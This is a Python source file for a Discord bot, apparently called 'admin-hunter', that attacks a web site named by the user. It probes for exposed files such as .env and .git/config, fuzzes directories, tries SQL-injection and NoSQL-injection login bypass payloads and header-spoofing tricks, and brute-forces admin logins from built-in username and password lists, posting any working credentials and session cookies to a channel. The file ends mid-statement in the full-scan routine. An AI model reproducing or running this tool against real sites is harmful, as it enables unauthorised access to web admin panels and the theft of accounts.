# language: Python 3.11, file: bot.py, target: Discord bot + advanced web hunter
# Keep-alive: start an HTTP server on PORT so Railway/Railpack treats it as a running service
# Env: DISCORD_TOKEN (required), GUILD_ID (optional), LOG_CHANNEL_ID (optional), PORT (Railway sets automatically)

import os
import re
import json
import time
import asyncio
import itertools
import datetime
import threading
import traceback
from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import urljoin

import requests
from bs4 import BeautifulSoup

try:
    import discord
    from discord import app_commands
    from discord.ext import commands
except Exception as e:
    print(f"[FATAL] discord import failed: {e}", flush=True)
    traceback.print_exc()
    raise SystemExit(1)

TOKEN = os.getenv("DISCORD_TOKEN", "").strip()
GUILD_ID = os.getenv("GUILD_ID", "").strip()
LOG_CHANNEL_ID = os.getenv("LOG_CHANNEL_ID", "").strip()
PORT = int(os.getenv("PORT", "8080"))

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"

USERS = ["admin","administrator","root","nanoteam","nano","team","webmaster","manager","user","staff"]
PASSWORDS = [
    "admin","admin123","password","password123","123456","12345678","123456789",
    "admin@123","Admin@123","P@ssw0rd","P@ssword123","qwerty","qwerty123",
    "letmein","welcome","welcome123","changeme","root","toor",
    "nanoteam","nanoteam123","nano123","team123","Nanoteam@123",
    "admin888","admin666","admin999","administrator","admin1","admin12",
    "passw0rd","Passw0rd!","Password1","Password123!","1234","111111",
]
SQLI = [
    ("admin","' OR '1'='1' -- "),
    ("admin","' OR '1'='1' #"),
    ("admin","admin' -- "),
    ("admin","admin'#"),
    ("' OR 1=1 -- ","x"),
    ("' OR 1=1#","x"),
    ("admin' OR '1'='1'/*","x"),
    ("admin","' OR 1=1-- -"),
    ("admin'--","x"),
    ("' OR 'x'='x","' OR 'x'='x"),
    ("admin' OR 1=1 LIMIT 1-- -","x"),
    ("admin\" OR \"1\"=\"1","x"),
    ("admin'/**/OR/**/1=1--","x"),
]
NOSQL = [{"$ne": None}, {"$gt": ""}, {"$regex": ".*"}, {"$exists": True}]
COMMON_FILES = [
    "/admin/","/admin/login","/admin/login.php","/admin/index.php",
    "/admin.php","/admin.bak","/admin.zip","/admin.tar.gz",
    "/.git/HEAD","/.git/config","/.env","/config.php",
    "/robots.txt","/sitemap.xml","/backup.zip","/db.sql",
    "/phpinfo.php","/info.php","/server-status","/.htaccess",
    "/api/admin","/api/v1/admin","/admin/api","/wp-admin/","/wp-login.php",
]
DIR_WORDLIST = [
    "admin","login","dashboard","panel","cpanel","manage","manager","backend",
    "api","v1","v2","auth","signin","signup","register","user","users",
    "config","backup","db","sql","test","dev","staging","internal",
    "static","assets","js","css","images","uploads","files","logs",
    "robots.txt","sitemap.xml","phpinfo.php","info.php",
]
HIT_RE = re.compile(r'dashboard|welcome|logout|sign out|admin panel|control panel|settings|profile|account', re.I)

STATE = {}
def get_state(cid):
    if cid not in STATE:
        STATE[cid] = {"target": None, "forms": [], "session": None, "last": {}}
    return STATE[cid]

# ---------- minimal HTTP keep-alive ----------
class HealthHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        body = b'{"ok":true,"service":"admin-hunter"}'
        self.send_response(200)
        self.send_header("Content-Type","application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)
    def log_message(self, *args):
        pass

def start_http():
    try:
        srv = HTTPServer(("0.0.0.0", PORT), HealthHandler)
        t = threading.Thread(target=srv.serve_forever, daemon=True)
        t.start()
        print(f"[HTTP] keep-alive on 0.0.0.0:{PORT}", flush=True)
    except Exception as e:
        print(f"[HTTP] failed: {e}", flush=True)

# ---------- hunter core ----------
def mksession():
    s = requests.Session()
    s.headers.update({
        "User-Agent": UA,
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
    })
    return s

def is_hit(r, bc, bl):
    if r is None: return False
    if r.status_code != bc: return True
    if abs(len(r.text) - bl) > 80: return True
    if HIT_RE.search(r.text or ""): return True
    return False

def parse_forms(html, base):
    soup = BeautifulSoup(html or "", "html.parser")
    out = []
    for f in soup.find_all("form"):
        action = urljoin(base, f.get("action") or "")
        method = (f.get("method") or "GET").upper()
        fields = {}
        for inp in f.find_all(["input","textarea","select"]):
            n = inp.get("name")
            if not n: continue
            t = (inp.get("type") or "text").lower()
            fields[n] = "" if t in ("text","password","email") else (inp.get("value") or "")
        out.append({"action":action,"method":method,"fields":fields})
    js_eps = set()
    for m in re.finditer(r'["\'](/api/[^"\']+|/auth/[^"\']+|/login[^"\']*)["\']', html or ""):
        js_eps.add(m.group(1))
    return out, sorted(js_eps)

def find_fields(fields):
    uf = next((k for k in fields if re.search(r'user|login|name|email|account', k, re.I)), None)
    pf = next((k for k in fields if re.search(r'pass|pwd|secret|pin', k, re.I)), None)
    return uf, pf

def do_login(s, action, method, fields, uf, pf, u, p, timeout=8):
    data = dict(fields); data[uf] = u; data[pf] = p
    try:
        if method == "POST":
            return s.post(action, data=data, timeout=timeout, allow_redirects=True)
        return s.get(action, params=data, timeout=timeout, allow_redirects=True)
    except Exception:
        return None

def do_json_login(s, url, u, p, timeout=8):
    try:
        return s.post(url, json={"username":u,"password":p,"user":u,"pass":p}, timeout=timeout, allow_redirects=True)
    except Exception:
        return None

def stage_recon(s, target):
    out = {"target": target, "forms": [], "headers": {}, "cookies": {}, "js_endpoints": []}
    try:
        r = s.get(target, allow_redirects=False, timeout=10)
    except Exception as e:
        out["error"] = str(e); return out
    out["status"] = r.status_code
    out["len"] = len(r.text)
    out["headers"] = {k:v for k,v in r.headers.items() if k.lower() in
                      ("server","www-authenticate","set-cookie","location","x-powered-by","cf-ray")}
    out["cookies"] = s.cookies.get_dict()
    if r.status_code in (301,302,303,307,308):
        loc = r.headers.get("Location","")
        try:
            r2 = s.get(urljoin(target, loc), timeout=10)
            out["redirect_to"] = loc
            out["status"] = r2.status_code
            out["len"] = len(r2.text)
            forms, eps = parse_forms(r2.text, target)
            out["forms"] = forms; out["js_endpoints"] = eps
        except Exception as e:
            out["redirect_error"] = str(e)
    else:
        forms, eps = parse_forms(r.text, target)
        out["forms"] = forms; out["js_endpoints"] = eps
    return out

def stage_files(s, base):
    out = []
    for p in COMMON_FILES:
        try:
            r = s.get(base.rstrip("/") + p, timeout=6, allow_redirects=False)
            if r.status_code != 404:
                out.append({"path":p,"status":r.status_code,"len":len(r.text)})
        except Exception:
            pass
    return out

def stage_dirfuzz(s, base):
    out = []
    for w in DIR_WORDLIST:
        try:
            r = s.get(base.rstrip("/") + "/" + w, timeout=6, allow_redirects=False)
            if r.status_code in (200,301,302,401,403):
                out.append({"path":"/"+w,"status":r.status_code,"len":len(r.text)})
        except Exception:
            pass
    return out

def stage_bypass(s, target, forms, js_eps):
    hits = []
    if forms:
        f = forms[0]; uf, pf = find_fields(f["fields"])
        if uf and pf:
            base = do_login(s, f["action"], f["method"], f["fields"], uf, pf, "zzz_nouser", "zzz_nopass")
            bc = base.status_code if base else 0; bl = len(base.text) if base else 0
            for u, p in SQLI:
                r = do_login(s, f["action"], f["method"], f["fields"], uf, pf, u, p)
                if r and is_hit(r, bc, bl):
                    hits.append({"type":"sqli","user":u,"pass":p,"status":r.status_code,
                                 "len":len(r.text),"cookie":s.cookies.get_dict()})
            for u, p in itertools.product(USERS[:5], PASSWORDS[:10]):
                r = do_login(s, f["action"], f["method"], f["fields"], uf, pf, u, p)
                if r and is_hit(r, bc, bl):
                    hits.append({"type":"default","user":u,"pass":p,"status":r.status_code,
                                 "len":len(r.text),"cookie":s.cookies.get_dict()})
            for n in NOSQL:
                pval = json.dumps(n)
                r = do_login(s, f["action"], f["method"], f["fields"], uf, pf, "admin", pval)
                if r and is_hit(r, bc, bl):
                    hits.append({"type":"nosql","user":"admin","pass":pval,"status":r.status_code,
                                 "len":len(r.text),"cookie":s.cookies.get_dict()})
    for ep in (js_eps or [])[:6]:
        url = urljoin(target, ep)
        try:
            base = s.post(url, json={"username":"zzz","password":"zzz"}, timeout=8)
            bc, bl = base.status_code, len(base.text)
        except Exception:
            continue
        for u, p in [("admin","' OR '1'='1' -- "),("admin","admin123"),("admin","admin")]:
            r = do_json_login(s, url, u, p)
            if r and is_hit(r, bc, bl):
                hits.append({"type":"json","url":ep,"user":u,"pass":p,"status":r.status_code,
                             "len":len(r.text),"cookie":s.cookies.get_dict()})
    header_tests = [
        {"X-Forwarded-For":"127.0.0.1"},
        {"X-Original-URL":"/admin"},
        {"X-Rewrite-URL":"/admin"},
        {"X-Forwarded-Host":"localhost"},
        {"X-Custom-IP-Authorization":"127.0.0.1"},
    ]
    for h in header_tests:
        try:
            r = s.get(target, headers=h, timeout=8, allow_redirects=False)
            if r.status_code == 200 and len(r.text) > 200:
                hits.append({"type":"header","headers":h,"status":r.status_code,"len":len(r.text)})
        except Exception:
            pass
    return hits

def stage_brute(s, target, forms, start, count):
    if not forms: return {"hits":[], "tested":0, "total":0, "next":0}
    f = forms[0]; uf, pf = find_fields(f["fields"])
    if not uf or not pf: return {"hits":[], "tested":0, "total":0, "next":0}
    base = do_login(s, f["action"], f["method"], f["fields"], uf, pf, "zzz_nouser", "zzz_nopass")
    if base is None: return {"hits":[], "tested":0, "total":0, "next":0}
    bc, bl = base.status_code, len(base.text)
    combos = list(itertools.product(USERS, PASSWORDS))
    total = len(combos)
    chunk = combos[start:start+count]
    hits = []
    for u, p in chunk:
        r = do_login(s, f["action"], f["method"], f["fields"], uf, pf, u, p)
        if r is None: continue
        if is_hit(r, bc, bl):
            hits.append({"user":u,"pass":p,"status":r.status_code,"len":len(r.text),
                         "cookie":s.cookies.get_dict()})
            if len(hits) >= 3: break
        time.sleep(0.05)
    return {"hits":hits, "tested":len(chunk), "total":total, "next":start+len(chunk)}

# ---------- discord bot ----------
intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix="!", intents=intents)
tree = bot.tree

async def dlog(text, level="INFO"):
    ts = datetime.datetime.now().strftime("%H:%M:%S")
    line = f"[{ts}] [{level}] {text}"
    print(line, flush=True)
    if LOG_CHANNEL_ID and bot.is_ready():
        try:
            ch = bot.get_channel(int(LOG_CHANNEL_ID))
            if ch:
                await ch.send(f"```{line}```")
        except Exception:
            pass

@bot.event
async def on_ready():
    await dlog(f"logged in as {bot.user}", "BOOT")
    try:
        if GUILD_ID:
            synced = await tree.sync(guild=discord.Object(id=int(GUILD_ID)))
        else:
            synced = await tree.sync()
        await dlog(f"synced {len(synced)} slash commands", "SYNC")
    except Exception as e:
        await dlog(f"sync error: {e}", "ERR")

@bot.event
async def on_command_error(ctx, error):
    await ctx.send(f"error: {error}")
    await dlog(f"command error: {error}", "ERR")

# ---------- embeds ----------
def embed_recon(r):
    e = discord.Embed(title="RECON", color=0x7ee787)
    if r.get("error"):
        e.color = 0xff7b72; e.description = f"error: {r['error']}"; return e
    e.add_field(name="status", value=f"{r.get('status')} (len={r.get('len')})", inline=True)
    if r.get("redirect_to"): e.add_field(name="redirect", value=r["redirect_to"][:200], inline=False)
    for k,v in (r.get("headers") or {}).items():
        e.add_field(name=k, value=str(v)[:200], inline=False)
    if r.get("cookies"): e.add_field(name="cookies", value=json.dumps(r["cookies"])[:500], inline=False)
    e.add_field(name="forms", value=str(len(r.get("forms",[]))), inline=True)
    e.add_field(name="js_eps", value=str(len(r.get("js_endpoints",[]))), inline=True)
    for i,f in enumerate(r.get("forms",[])[:2]):
        e.add_field(name=f"form[{i}]",
            value=f"{f['method']} {f['action'][:100]}\nfields: {', '.join(f['fields'].keys())}"[:500],
            inline=False)
    if r.get("js_endpoints"):
        e.add_field(name="endpoints", value=", ".join(r["js_endpoints"][:5])[:400], inline=False)
    return e

def embed_paths(title, items):
    e = discord.Embed(title=f"{title} — {len(items)}", color=0x7ee787 if items else 0x79c0ff)
    e.description = "\n".join(f"`{x['status']}` `{x['path']}` ({x['len']})" for x in items[:25]) if items else "— none —"
    return e

def embed_hits(title, hits):
    e = discord.Embed(title=f"{title} — {len(hits)} hit", color=0x7ee787 if hits else 0x79c0ff)
    if not hits: e.description = "— no hit —"; return e
    lines = []
    for h in hits[:15]:
        t = h.get("type","?")
        u = h.get("user",""); p = h.get("pass",""); s = h.get("status","")
        extra = h.get("url","") or json.dumps(h.get("headers",{}))
        lines.append(f"`{t}` {u}/{p} → {s} {extra[:80]}")
    e.description = "\n".join(lines)[:4000]
    return e

def embed_brute(r):
    e = discord.Embed(title=f"BRUTE — {len(r['hits'])} hit", color=0x7ee787 if r["hits"] else 0x79c0ff)
    e.description = (
        f"tested: **{r['tested']}** / **{r['total']}** · next: `{r['next']}`\n"
        + ("\n".join(f"`{h['user']}` / `{h['pass']}` → {h['status']}" for h in r["hits"]) if r["hits"] else "— none —")
    )
    return e

# ---------- menu ----------
class MenuView(discord.ui.View):
    def __init__(self, channel_id):
        super().__init__(timeout=None)
        self.channel_id = channel_id

    @discord.ui.button(label="Recon", style=discord.ButtonStyle.primary, row=0)
    async def btn_recon(self, interaction, button):
        st = get_state(self.channel_id)
        if not st["target"]:
            await interaction.response.send_message("no target — ใช้ `/target <url>` ก่อน", ephemeral=True); return
        await interaction.response.defer()
        s = mksession(); r = await asyncio.to_thread(stage_recon, s, st["target"])
        st["forms"] = r.get("forms", []); st["last"]["recon"] = r
        await dlog(f"recon {st['target']} -> {r.get('status')}", "RECON")
        await interaction.followup.send(embed=embed_recon(r))

    @discord.ui.button(label="Files", style=discord.ButtonStyle.secondary, row=0)
    async def btn_files(self, interaction, button):
        st = get_state(self.channel_id)
        if not st["target"]:
            await interaction.response.send_message("no target", ephemeral=True); return
        await interaction.response.defer()
        s = mksession(); r = await asyncio.to_thread(stage_files, s, st["target"])
        st["last"]["files"] = r
        await dlog(f"files {st['target']} -> {len(r)} found", "FILES")
        await interaction.followup.send(embed=embed_paths("FILES", r))

    @discord.ui.button(label="DirFuzz", style=discord.ButtonStyle.secondary, row=0)
    async def btn_dirfuzz(self, interaction, button):
        st = get_state(self.channel_id)
        if not st["target"]:
            await interaction.response.send_message("no target", ephemeral=True); return
        await interaction.response.defer()
        s = mksession(); r = await asyncio.to_thread(stage_dirfuzz, s, st["target"])
        st["last"]["dirfuzz"] = r
        await dlog(f"dirfuzz {st['target']} -> {len(r)} found", "DIRFUZZ")
        await interaction.followup.send(embed=embed_paths("DIRFUZZ", r))

    @discord.ui.button(label="Bypass Login", style=discord.ButtonStyle.danger, row=1)
    async def btn_bypass(self, interaction, button):
        st = get_state(self.channel_id)
        if not st["target"]:
            await interaction.response.send_message("no target", ephemeral=True); return
        await interaction.response.defer()
        s = mksession()
        if not st["forms"]:
            rec = await asyncio.to_thread(stage_recon, s, st["target"])
            st["forms"] = rec.get("forms", [])
            st["last"]["recon"] = rec
        js_eps = st["last"].get("recon", {}).get("js_endpoints", [])
        hits = await asyncio.to_thread(stage_bypass, s, st["target"], st["forms"], js_eps)
        st["last"]["bypass"] = hits
        await dlog(f"bypass {st['target']} -> {len(hits)} hit", "BYPASS")
        await interaction.followup.send(embed=embed_hits("BYPASS", hits))

    @discord.ui.button(label="Brute", style=discord.ButtonStyle.secondary, row=1)
    async def btn_brute(self, interaction, button):
        st = get_state(self.channel_id)
        if not st["target"]:
            await interaction.response.send_message("no target", ephemeral=True); return
        await interaction.response.defer()
        s = mksession()
        if not st["forms"]:
            rec = await asyncio.to_thread(stage_recon, s, st["target"])
            st["forms"] = rec.get("forms", [])
        r = await asyncio.to_thread(stage_brute, s, st["target"], st["forms"], 0, 60)
        st["last"]["brute"] = r
        await dlog(f"brute {st['target']} -> {len(r['hits'])} hit / {r['tested']} tested", "BRUTE")
        await interaction.followup.send(embed=embed_brute(r))

    @discord.ui.button(label="Full Scan", style=discord.ButtonStyle.success, row=2)
    async def btn_full(self, interaction, button):
        st = get_state(self.channel_id)
        if not st["target"]:
            await interaction.response.send_message("no target", ephemeral=True); return
        await interaction.response.defer()
        await run_full(interaction, self.channel_id, st["target"])

    @discord.ui.button(label="Show Log", style=discord.ButtonStyle.primary, row=2)
    async def btn_log(self, interaction, button):
        st = get_state(self.channel_id)
        txt = json.dumps(st["last"], indent=2, ensure_ascii=False)[:1900] if st["last"] else "no log yet"
        await interaction.response.send_message(f"```json\n{txt}\n```", ephemeral=True)

# ---------- full scan ----------
async def run_full(interaction, channel_id, target):
    s = mksession()
    st = get_state(channel_id)
    await dlog(f"FULL SCAN start {target}", "FULL")
    rec = await asyncio.to_thread(stage_recon, s, target)
    st["forms"] = rec.get("forms", [])
    fl = await asyncio.to_thread(stage_files, s, target)
    df = await asyncio.to_thread(stage_dirfuzz, s, target)
    hits = await asyncio.to_thread(stage_bypass, s, target, st["forms"], rec.get("js_endpoints", []))
    start = 0; total = 1; all_hits = []; batch = 0
    while start < total and batch < 12:
        r = await asyncio.to_thread(stage_brute, s, target, st["forms"], start, 40)
        total = r.get("total",0); start = 
